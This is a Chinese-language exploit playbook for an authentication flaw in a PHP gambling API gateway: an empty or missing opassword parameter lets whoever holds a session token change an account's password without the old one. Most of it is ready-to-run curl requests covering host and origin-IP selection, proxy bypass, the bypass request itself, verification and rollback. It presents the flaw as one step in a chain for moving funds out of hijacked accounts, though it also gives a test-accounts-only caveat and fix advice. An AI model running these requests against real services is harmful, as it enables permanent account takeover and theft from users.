# 自研 PHP module 路由网关 /users/changePassword：空 opassword 短路旧口令校验

## 0. 一句话结论

`POST /api/v1/index.php`，`module=/users/changePassword`：只要 `opassword` **传空串**或**整个省略该键**，服务端就不进旧口令校验分支，直接回 85B `{"status":"SUCCESS","data":null}` 并**真实改写登录口令** —— 新口令可登录、旧口令立即失效（`syncData.changePassword` 标志被置 0）。

关键点：该接口**确实存在**旧口令校验分支（传错误旧口令会回 `Old password incorrect.`），所以这不是「首次设置密码」语义，而是**条件式校验被空值短路**的真绕过。

⇒ 任何拿到有效 `accessId` + `accessToken` 的一方（token 泄露 / 共享设备 / 存储型 XSS 取 token / 日志或 Referer 泄露）可一步永久接管账号。**单独不构成伪造入金**，但它是资金外流链上「把账号固化为我方独占」的那一环。

## 1. 前置条件

1. 目标为 `POST /api/v1/index.php` + form-urlencoded `module=` 参数路由的 PHP 多租户博彩网关；响应统一包裹 `{"status","data","timestamp","runTime"}`。
2. 一个有效会员会话：`accessId` + `accessToken`（由 `module=/users/login` 换发；**纯 form body 参数**，无 Cookie、无 Authorization 头）。
3. `merchantId` 为目标租户号。
4. 请求必须发到**该 merchantId 装载 module 路由的那个 Host**。本实例该 Host 与主站同源站 IP；打主站前端域名会得到 SPA 404 / 权限档，是典型假阴性来源。
5. 账号可零成本自建（同网关邮箱注册链）。**只操自建账号**，改完立即改回。

## 2. 通道与基线（必做）

```bash
BASE=https://<API_HOST>
R="--resolve <API_HOST>:443:<ORIGIN_IP>"
MID=<merchantId>; AID=<accessId>; TOK=<accessToken>
C='Content-Type: application/x-www-form-urlencoded'

# 2.1 信道自检：不存在的 module → 200/108B "Invalid Action!"（证明网关与 Host 正确）
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" -H "$C" \
  --data "module=/zzqxnope/zzqxnope&merchantId=$MID" -w '\n[%{http_code} %{size_download}]\n'

# 2.2 取会话
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" -H "$C" \
  --data "module=/users/login&merchantId=$MID&mobile=<MOBILE>&password=<PWD>"
# 期望 200/约252B {"status":"SUCCESS","data":{"id":"<accessId>","token":"<accessToken>"}}

# 2.3 无 token 对照：module=/users/getCredit&merchantId=$MID → 200/108B {"message":"Invalid Access!"}
```

请求必须 `--noproxy '*'` 直连（或 `--resolve` 指定回源），经前置代理/中间盒会改写响应，得出「全阴性」的假结论。串行 pacing ≥2s，零并发。

## 3. 四步判定（顺序不能改）

### 3.1 对照组：错误旧口令必须被拒

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" -H "$C" \
  --data "module=/users/changePassword&merchantId=$MID&accessId=$AID&accessToken=$TOK&opassword=WrongOld9999&npassword=<NEW1>"
# 期望：200，正文 "Old password incorrect."
```

这一步证明该校验分支真实存在，且能被错误口令触发 —— 没有它，后面的「空值成功」可能被误读成「本接口无需旧口令」的常态。

### 3.2 决定性一发：`opassword` 传空串

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" -H "$C" \
  --data "module=/users/changePassword&merchantId=$MID&accessId=$AID&accessToken=$TOK&opassword=&npassword=<NEW2>"
# 期望：200 / 85B  {"status":"SUCCESS","data":null}
```

### 3.3 同族形态：完全省略 `opassword` 键

```bash
--data "module=/users/changePassword&merchantId=$MID&accessId=$AID&accessToken=$TOK&npassword=<NEW2>"
# 同样 200 / 85B SUCCESS
```

两种形态都成立 ⇒ 漏洞不是「空串恰好等于空口令」，而是**校验以参数非空为开关**。

### 3.4 落地复核（判真，缺一不可）

```bash
# a. 新口令可登录
curl ... --data "module=/users/login&merchantId=$MID&mobile=<MOBILE>&password=<NEW2>"
#    期望 200/约252B SUCCESS 并返回新 token

# b. 旧口令立即失效
curl ... --data "module=/users/login&merchantId=$MID&mobile=<MOBILE>&password=<OLD>"
#    期望 107B "Invalid Login."

# c. 回读 module=/users/syncData：changePassword 标志被置 0
```

只有 a+b（可加 c）同时成立，才排除「85B SUCCESS 只是空回执」。

### 3.5 收尾复原

```bash
curl ... --data "module=/users/changePassword&merchantId=$MID&accessId=$AID&accessToken=$TOK&opassword=&npassword=<OLD>"
curl ... --data "module=/users/login&merchantId=$MID&mobile=<MOBILE>&password=<OLD>"   # 复登成功即已复原
```

## 4. 判据速查

| 观察 | 判定 |
|---|---|
| `opassword=错误值` 回 `Old password incorrect.` | 校验分支存在（对照组成立） |
| `opassword=`（空串）回 200/85B `SUCCESS` | 校验被短路 |
| 整键省略 `opassword` 同样 85B `SUCCESS` | 进一步确认「非空才校验」的实现缺陷 |
| 新口令登录 200/252B SUCCESS + 旧口令 107B `Invalid Login.` | 真实改密，非空回执 ⇒ 漏洞确认 |
| `syncData` 的 `changePassword` 标志置 0 | 服务端状态确实翻转 |
| 只带 `accessId` 不带 `accessToken` 回 108B `Invalid Access!` | 仍需有效会话（不是匿名改任意人密码） |
| 空 `opassword` 回 `Old password incorrect.` | 该 build 已修复或参数名不同，别硬判 |

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部 000 / TLS EOF | 走了 mitm 代理或前置中间盒；加 `--noproxy '*'` + `--resolve` 直连源站 |
| 108B `{"message":"Invalid Access!"}` | `accessId`/`accessToken` 失效，或 Host 不是该租户的 API Host |
| SPA HTML / 404（约 310B） | 打到了主站前端域；换该租户装载 module 路由的 Host |
| 85B `SUCCESS` 但新口令登不上 | 只拿到空回执：核对 `npassword` 字段名（是否有 `npassword2`/`confirmPassword`）、是否有前端加密；或该 build 已修复 |
| 空 `opassword` 仍回 `Old password incorrect.` | 已修复（改为无条件校验），本条不成立 |
| 改密后原账号被踢/登不上 | 这是**预期**：旧口令即时失效。务必先确认手里握着新口令，并在验证后改回 |

## 6. 边界与定级

1. **需要有效会话**：仅带 `accessId` 不带 `accessToken` → 108B `Invalid Access!`。因此不是「匿名改任意人密码」，而是「会话持有者的永久账号接管」（broken authentication / unverified password change）。
2. 无验证码、无邮件确认、无二次验证、无频率限制。
3. 该 module 在会员面 `/users/*` 命名空间下，普通会员即可调用，不需要管理员角色。
4. 对原主影响不可逆：一旦改密，原主立即被锁在门外。**只在自建账号上验证，并在收尾改回**。
5. 单独不产生余额变化，不满足「伪造入金」判据；但与同网关的 KYC/绑卡自助门、提现接口组合时，可保证提现链路上账号不被原主夺回。

## 7. 修复建议（写报告用）

1. 旧口令校验不能以「参数是否为空」作为是否校验的开关：`opassword` 为空时应当**拒绝**（`Old password required`），而不是跳过校验。
2. 改密接口要求二次认证（当前口令 + 短信/邮箱 OTP）。
3. 改密成功后吊销该账号其它会话，并记录审计日志（来源 IP、UA、时间）。
4. 对所有 `module=` 路由的写接口做统一鉴权收口，避免「按 module 名分发、由各 handler 自行决定校验」的碎片化实现。